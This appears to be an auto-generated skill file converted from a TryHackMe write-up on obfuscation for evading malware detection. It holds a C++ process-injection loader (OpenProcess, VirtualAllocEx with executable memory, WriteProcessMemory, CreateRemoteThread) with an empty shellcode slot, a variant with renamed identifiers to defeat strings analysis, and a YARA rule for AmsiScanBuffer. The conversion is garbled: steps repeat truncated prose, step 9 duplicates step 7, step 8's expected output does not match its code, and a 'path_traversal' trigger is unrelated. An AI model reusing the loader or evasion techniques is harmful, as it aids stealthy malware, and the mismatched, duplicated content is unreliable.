---
id: challenge-obfuscation-principles-b52bb9
name: Obfuscation Principles
description: Obfuscation is an essential component of detection evasion methodology and preventing analysis of malicious software. Obfuscation originated to protect software and intellectual property from being stolen or reproduced. While it is still widely used for its original purpose, adversaries have adapted its use for malicious intent. In this room, we will observe obfuscation from multiple perspectives and break down obfuscation methods. Learning Objectives Learn how to evade modern detection engineering using tool-agnostic obfuscation Understand the principles of obfuscation and its origins from in
category: web
triggers: [obfuscation principles, path_traversal, unknown, obfuscation, principles]
tools: [python, strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-c24e146395cb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Obfuscation Principles

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-c24e146395cb.json` (`TECH-2B9C0F3739C8C7F7`)
**Source validation:** `imported`

## When to use

- Obfuscation Principles
- path_traversal
- Unknown

## Steps

### 1. Object Concatenation

Concatenation is a common programming concept that combines two separate objects into one object, such as a string. A pre-defined operator defines where the concatenation will occur to combine two independent objects. Below is a generic example of string concatenation in Python. Depending on the language used in a program, there may be different or multiple pre-defined operators than can be used for concatenation. Below is a small table of common languages and their corresponding pre-defined ope Documented artifact: ┌──(kali㉿kali)-[~] └─$ python Python 3.10.5 (main, Jun 8 2022, 09:26:22) [GCC 11.3.0] on linux Type "help", "copyright", "credits" or "license" for more information. >>> a = "hi " >>> b = "dog" >>> c = a + b >>> print(c) hi dog

### 2. Object Concatenation (command 2)

Concatenation is a common programming concept that combines two separate objects into one object, such as a string. A pre-defined operator defines where the concatenation will occur to combine two independent objects. Below is a generic example of string concatenation in Python. Depending on the language used in a program, there may be different or multiple pre-defined operators than can be used for concatenation. Below is a small table of common languages and their corresponding pre-defined ope Documented artifact: >>> A = "Hello " >>> B = "THM" >>> C = A + B >>> print(C) Hello THM >>>

### 3. Object Concatenation (command 3)

Concatenation is a common programming concept that combines two separate objects into one object, such as a string. A pre-defined operator defines where the concatenation will occur to combine two independent objects. Below is a generic example of string concatenation in Python. Depending on the language used in a program, there may be different or multiple pre-defined operators than can be used for concatenation. Below is a small table of common languages and their corresponding pre-defined ope Documented artifact: rule ExampleRule { strings: $text_string = "AmsiScanBuffer" $hex_string = { B8 57 00 07 80 C3 } condition: $my_text_string or $my_hex_string }

### 4. Code Flow and Logic

Control flow is a critical component of a program’s execution that will define how a program will logically proceed. Logic is one of the most significant determining factors to an application’s control flow and encompasses various uses such as if/else statements or for loops. A program will traditionally execute from the top-down; when a logic statement is encountered, it will continue execution by following the statement. Below is a table of some logic statements you may encounter when dealing Documented artifact: x = 10 if(x > 7): print("This executes") else: print("This is ignored")

### 5. Arbitrary Control Flow Patterns

To craft arbitrary control flow patterns we can leverage maths, logic, and/or other complex algorithms to inject a different control flow into a malicious function. We can leverage predicates to craft these complex logic and/or mathematical algorithms. Predicates refer to the decision-making of an input function to return true or false. Breaking this concept down at a high level, we can think of a predicate similar to the condition an if statement uses to determine if a code block will be execut Documented artifact: x = 0 while(x > 1): if(x%2==1): x=x*3+1 else: x=x/2 if(x==1): print("hello!")

**Expected:** return true or false.

### 6. Arbitrary Control Flow Patterns (command 2)

To craft arbitrary control flow patterns we can leverage maths, logic, and/or other complex algorithms to inject a different control flow into a malicious function. We can leverage predicates to craft these complex logic and/or mathematical algorithms. Predicates refer to the decision-making of an input function to return true or false. Breaking this concept down at a high level, we can think of a predicate similar to the condition an if statement uses to determine if a code block will be execut Documented artifact: x = 3 swVar = 1 a = 112340857612345 b = 1122135047612359087 i = 0 case_1 = ["T","d","4","3","3","3","e","1","g","w","p","y","8","4"] case_2 = ["1a","H","3a","4a","5a","3","7a","8a","d","10a","11a","12a","!","14a"] case_3 = ["1b","2b","M","4b","5b","6b","c","8b","9b","3","11b","12b","13b","14b"] case_4 = ["1c","2c","3c","{","5c","6c","7c","8c","9c","10c","d","12c","13c","14c"] case_5 = ["1d","2d","3d","4d","D","6d","7d","o","9d","10d","11d","!","13d","14d"] case_6 = ["1e","2

**Expected:** return true or false.

### 7. Protecting and Stripping Identifiable Information

﻿Identifiable information can be one of the most critical components an analyst can use to dissect and attempt to understand a malicious program. By limiting the amount of identifiable information (variables, function names, etc.), an analyst has, the better chance an attacker has they won't be able to reconstruct its original function. At a high level, we should consider three different types of identifiable data: code structure, object names, and file/compilation properties. In this task, we w

```bash
#include "windows.h"
#include 
#include 
using namespace std;

int main(int argc, char* argv[])
{
	unsigned char shellcode[] = "";

	HANDLE processHandle;
	HANDLE remoteThread;
	PVOID remoteBuffer;
	string leaked = "This was leaked in the strings";

	processHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
	cout << "Handle obtained for" << processHandle;
	remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof shellcode, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
	cout << "Buffer Created";
	WriteProcessMemory(processHandle, remoteBuffer, shellcode, sizeof shellcode, NULL);
	cout << "Process written with buffer" << remoteBuffer;
	remoteThread = CreateRemoteThread(processHandle, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, NULL, 0, NULL);
	CloseHandle(processHandle);
	cout << "Closing handle" << processHandle;
	cout << leaked;

	return 0;
}
```

**Expected:** C:\>.\strings.exe "\Injector.exe" Strings v2.54 - Search for ANSI and Unicode strings in binary images. Copyright (C) 1999-2021 Mark Russinovich Sysinternals - www.sysinternals.com !This program cannot be run in DOS mode. >FU z'; z'; ... [snip] ... Y_^[ leaked shellcode 2_^[] ... [snip] ... std::_Adjust_manually_vector_aligned "invalid argument" string too long This was leaked in the strings Handle obtained for Buffer Created Process written with buffer Closing handle std::_Allocate_manually_vec

### 8. Protecting and Stripping Identifiable Information (command 2)

﻿Identifiable information can be one of the most critical components an analyst can use to dissect and attempt to understand a malicious program. By limiting the amount of identifiable information (variables, function names, etc.), an analyst has, the better chance an attacker has they won't be able to reconstruct its original function. At a high level, we should consider three different types of identifiable data: code structure, object names, and file/compilation properties. In this task, we w

```bash
#include "windows.h"

int main(int argc, char* argv[])
{
	unsigned char awoler[] = "";

	HANDLE awerfu;
	HANDLE rwfhbf;
	PVOID iauwef;

	awerfu = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
	iauwef = VirtualAllocEx(awerfu, NULL, sizeof awoler, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
	WriteProcessMemory(awerfu, iauwef, awoler, sizeof awoler, NULL);
	rwfhbf = CreateRemoteThread(awerfu, NULL, 0, (LPTHREAD_START_ROUTINE)iauwef, NULL, 0, NULL);
	CloseHandle(awerfu);

	return 0;
}
```

**Expected:** C:\>.\strings.exe "\Injector.exe" Strings v2.54 - Search for ANSI and Unicode strings in binary images. Copyright (C) 1999-2021 Mark Russinovich Sysinternals - www.sysinternals.com !This program cannot be run in DOS mode. >FU z'; z'; ... [snip] ... Y_^[ leaked shellcode 2_^[] ... [snip] ... std::_Adjust_manually_vector_aligned "invalid argument" string too long This was leaked in the strings Handle obtained for Buffer Created Process written with buffer Closing handle std::_Allocate_manually_vec

### 9. Protecting and Stripping Identifiable Information (command 3)

﻿Identifiable information can be one of the most critical components an analyst can use to dissect and attempt to understand a malicious program. By limiting the amount of identifiable information (variables, function names, etc.), an analyst has, the better chance an attacker has they won't be able to reconstruct its original function. At a high level, we should consider three different types of identifiable data: code structure, object names, and file/compilation properties. In this task, we w

```bash
#include "windows.h"
#include 
#include 
using namespace std;

int main(int argc, char* argv[])
{
	unsigned char shellcode[] = "";

	HANDLE processHandle;
	HANDLE remoteThread;
	PVOID remoteBuffer;
	string leaked = "This was leaked in the strings";

	processHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
	cout << "Handle obtained for" << processHandle;
	remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof shellcode, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
	cout << "Buffer Created";
	WriteProcessMemory(processHandle, remoteBuffer, shellcode, sizeof shellcode, NULL);
	cout << "Process written with buffer" << remoteBuffer;
	remoteThread = CreateRemoteThread(processHandle, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, NULL, 0, NULL);
	CloseHandle(processHandle);
	cout << "Closing handle" << processHandle;
	cout << leaked;

	return 0;
}
```

**Expected:** C:\>.\strings.exe "\Injector.exe" Strings v2.54 - Search for ANSI and Unicode strings in binary images. Copyright (C) 1999-2021 Mark Russinovich Sysinternals - www.sysinternals.com !This program cannot be run in DOS mode. >FU z'; z'; ... [snip] ... Y_^[ leaked shellcode 2_^[] ... [snip] ... std::_Adjust_manually_vector_aligned "invalid argument" string too long This was leaked in the strings Handle obtained for Buffer Created Process written with buffer Closing handle std::_Allocate_manually_vec

## Placeholders to review

`HANDLE`, `PVOID`, `PROCESS_ALL_ACCESS`, `FALSE`, `DWORD`, `NULL`, `MEM_RESERVE`, `MEM_COMMIT`, `PAGE_EXECUTE_READWRITE`, `LPTHREAD_START_ROUTINE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
